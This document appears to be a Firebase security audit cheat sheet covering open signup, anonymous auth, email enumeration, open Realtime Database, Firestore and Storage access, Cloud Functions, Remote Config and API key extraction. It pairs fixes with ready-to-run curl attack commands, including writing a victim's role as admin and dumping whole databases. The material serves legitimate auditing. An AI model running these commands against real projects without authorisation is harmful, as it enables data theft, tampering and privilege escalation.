# Firebase Security Vulnerability Patterns

---

## 1. OPEN EMAIL/PASSWORD SIGNUP (Critical)

**Problem:** Firebase Auth allows anyone to create accounts via Identity Toolkit API, even if app UI doesn't expose registration.

```bash
# Create arbitrary account via API
curl -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@evil.com","password":"Password123!","returnSecureToken":true}' \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIza<YOUR_KEY>"
```

**Impact:** Bypass invite-only systems, access authenticated-only resources, exhaust auth quotas.

**Audit:** Test `accounts:signUp`; verify `ADMIN_ONLY_OPERATION` error returned; confirm user creation restricted to Admin SDK.

---

## 2. ANONYMOUS AUTHENTICATION ENABLED (High)

**Problem:** Anonymous auth creates real Firebase users with valid tokens, bypassing `auth != null` rules.

```bash
curl -X POST -H "Content-Type: application/json" \
  -d '{"returnSecureToken":true}' \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIzaXXXXXX"
```

Access "authenticated" resources with anonymous token:
```bash
curl "https://PROJECT.firebaseio.com/users.json?auth=eyJhbGciOiJSUzI1NiIs..."
```

**Secure rules** must use `auth.provider !== 'anonymous'` and `auth.token.email_verified == true`.

**Audit:** Get anon token; test DB/storage access; check if rules distinguish anon vs real users.

---

## 3. EMAIL ENUMERATION (Medium)

**Problem:** `createAuthUri` endpoint reveals whether email is registered.

```bash
curl -X POST -H "Content-Type: application/json" \
  -d '{"identifier":"victim@company.com","continueUri":"https://localhost"}' \
  "https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=AIzaXXXXXX"
```

Response leaks `"registered": true/false` and `"signinMethods"` array.

**Fix:** Enable email enumeration protection in Firebase Console → Authentication → Settings.

---

## 4. REALTIME DATABASE UNAUTHENTICATED READ (Critical)

```bash
curl "https://PROJECT-ID.firebaseio.com/.json"
curl "https://PROJECT-ID.firebaseio.com/.json?shallow=true"
curl "https://PROJECT-ID.firebaseio.com/users.json"
```

**Audit:** Test root read, shallow query, common paths (`users`, `messages`, `orders`, `config`, `admin`), check for PII/API keys.

---

## 5. REALTIME DATABASE UNAUTHENTICATED WRITE (Critical)

```bash
# Write arbitrary data
curl -X PUT -H "Content-Type: application/json" \
  -d '{"attacker":"was_here"}' \
  "https://PROJECT-ID.firebaseio.com/pwned.json"

# Overwrite existing data
curl -X PUT -H "Content-Type: application/json" \
  -d '{"role":"admin"}' \
  "https://PROJECT-ID.firebaseio.com/users/victim_uid/profile.json"
```

**Impact:** Data tampering, privilege escalation, inject malicious content, data deletion.

**Audit:** Test write to `/_security_test.json`; attempt to modify existing paths; clean up test data.

---

## 6. FIRESTORE OPEN DOCUMENT ACCESS (Critical)

```bash
# List root collections
curl "https://firestore.googleapis.com/v1/projects/PROJECT-ID/databases/(default)/documents"

# Read specific collection
curl "https://firestore.googleapis.com/v1/projects/PROJECT-ID/databases/(default)/documents/users"

# Write attack
curl -X POST -H "Content-Type: application/json" \
  -d '{"fields":{"role":{"stringValue":"admin"},"injected":{"booleanValue":true}}}' \
  "https://firestore.googleapis.com/v1/projects/PROJECT-ID/databases/(default)/documents/users"
```

Sensitive collections: `users`, `accounts`, `orders`, `payments`, `messages`, `config`, `admin`, `secrets`, `tokens`, `credentials`, `sessions`

---

## 7. FIREBASE STORAGE BUCKET LISTING (High)

```bash
curl "https://firebasestorage.googleapis.com/v0/b/PROJECT-ID.appspot.com/o"
```

Download exposed files:
```bash
curl "https://firebasestorage.googleapis.com/v0/b/PROJECT-ID.appspot.com/o/user_uploads%2Fprivate_document.pdf?alt=media"
```

**Audit:** Test bucket listing; check both `.appspot.com` and raw bucket names; look for `.sql`, `.pdf`, `.json`, `.env`; check backup/admin directories.

---

## 8. FIREBASE STORAGE UNAUTHENTICATED UPLOAD (Critical)

```bash
curl -X POST -H "Content-Type: text/plain" \
  --data-binary "malicious content here" \
  "https://firebasestorage.googleapis.com/v0/b/PROJECT-ID.appspot.com/o?uploadType=media&name=pwned.txt"
```

**Impact:** Storage quota exhaustion (billing DoS), malware hosting, phishing pages, legal liability.

---

## 9. CLOUD FUNCTIONS UNAUTHENTICATED ACCESS (Medium-High)

```bash
curl -X POST -H "Content-Type: application/json" \
  -d '{"data":{}}' \
  "https://us-central1-PROJECT-ID.cloudfunctions.net/adminFunction"
```

Function names to enumerate: `login`, `register`, `createUser`, `processPayment`, `sendEmail`, `generateToken`, `admin`, `debug`, `webhook`

Regions: `us-central1`, `us-east1`, `europe-west1`, `asia-east1`

**Audit:** 404=doesn't exist; 401/403=exists+protected; 200=accessible.

---

## 10. REMOTE CONFIG PUBLIC EXPOSURE (Medium)

```bash
curl -H "x-goog-api-key: AIza<YOUR_KEY>" \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/PROJECT-ID/remoteConfig"
```

May expose: internal API endpoints, feature flags, hardcoded secrets, debug settings.

---

## 11. INSECURE SECURITY RULES PATTERNS

Common mistakes:
- **Trusting client data** — client controls `isAdmin` field in rules
- **Missing validation** — no field validation on writes; arbitrary fields injected
- **Overly broad wildcards** — `match /{document=**}` grants authenticated users access to ALL data
- **Client-manipulated timestamps** — `resource.data.publishDate <= request.time`

**Secure pattern:** Use `get()` to check admin status from trusted server-side document; validate all required fields; restrict wildcards.

---

## 12. API KEY EXPOSURE AND MISUSE

Extraction locations:
```
google-services.json          → client[].api_key[].current_key
res/values/strings.xml        → google_api_key, firebase_api_key
assets/*.json                 → apiKey, api_key
Smali code                    → const-string with "AIza"
```

Format: `AIza[A-Za-z0-9_-]{35}`

| API | Risk | Mitigation |
|-----|------|------------|
| Identity Toolkit | Account creation, enumeration | Restrict signup, enable protections |
| Realtime Database | Read/write if rules allow | Proper security rules |
| Remote Config | Read config parameters | Don't store secrets |
| Cloud Messaging | Send push notifications | Use server keys server-side only |

---

## Quick Reference: Testing Commands

```bash
# Authentication Tests
curl -X POST -H "Content-Type: application/json" \
  -d '{"email":"test@test.com","password":"Test123!","returnSecureToken":true}' \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=API_KEY"

# Anonymous Auth
curl -X POST -H "Content-Type: application/json" \
  -d '{"returnSecureToken":true}' \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=API_KEY"

# Realtime Database
curl "https://PROJECT.firebaseio.com/.json"
curl "https://PROJECT.firebaseio.com/.json?shallow=true"

# Firestore
curl "https://firestore.googleapis.com/v1/projects/PROJECT/databases/(default)/documents"

# Storage
curl "https://firebasestorage.googleapis.com/v0/b/PROJECT.appspot.com/o"

# Remote Config
curl -H "x-goog-api-key: API_KEY" \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/PROJECT/remoteConfig"

# Cloud Functions
curl "https://us-central1-PROJECT.cloudfunctions.net/functionName"
```
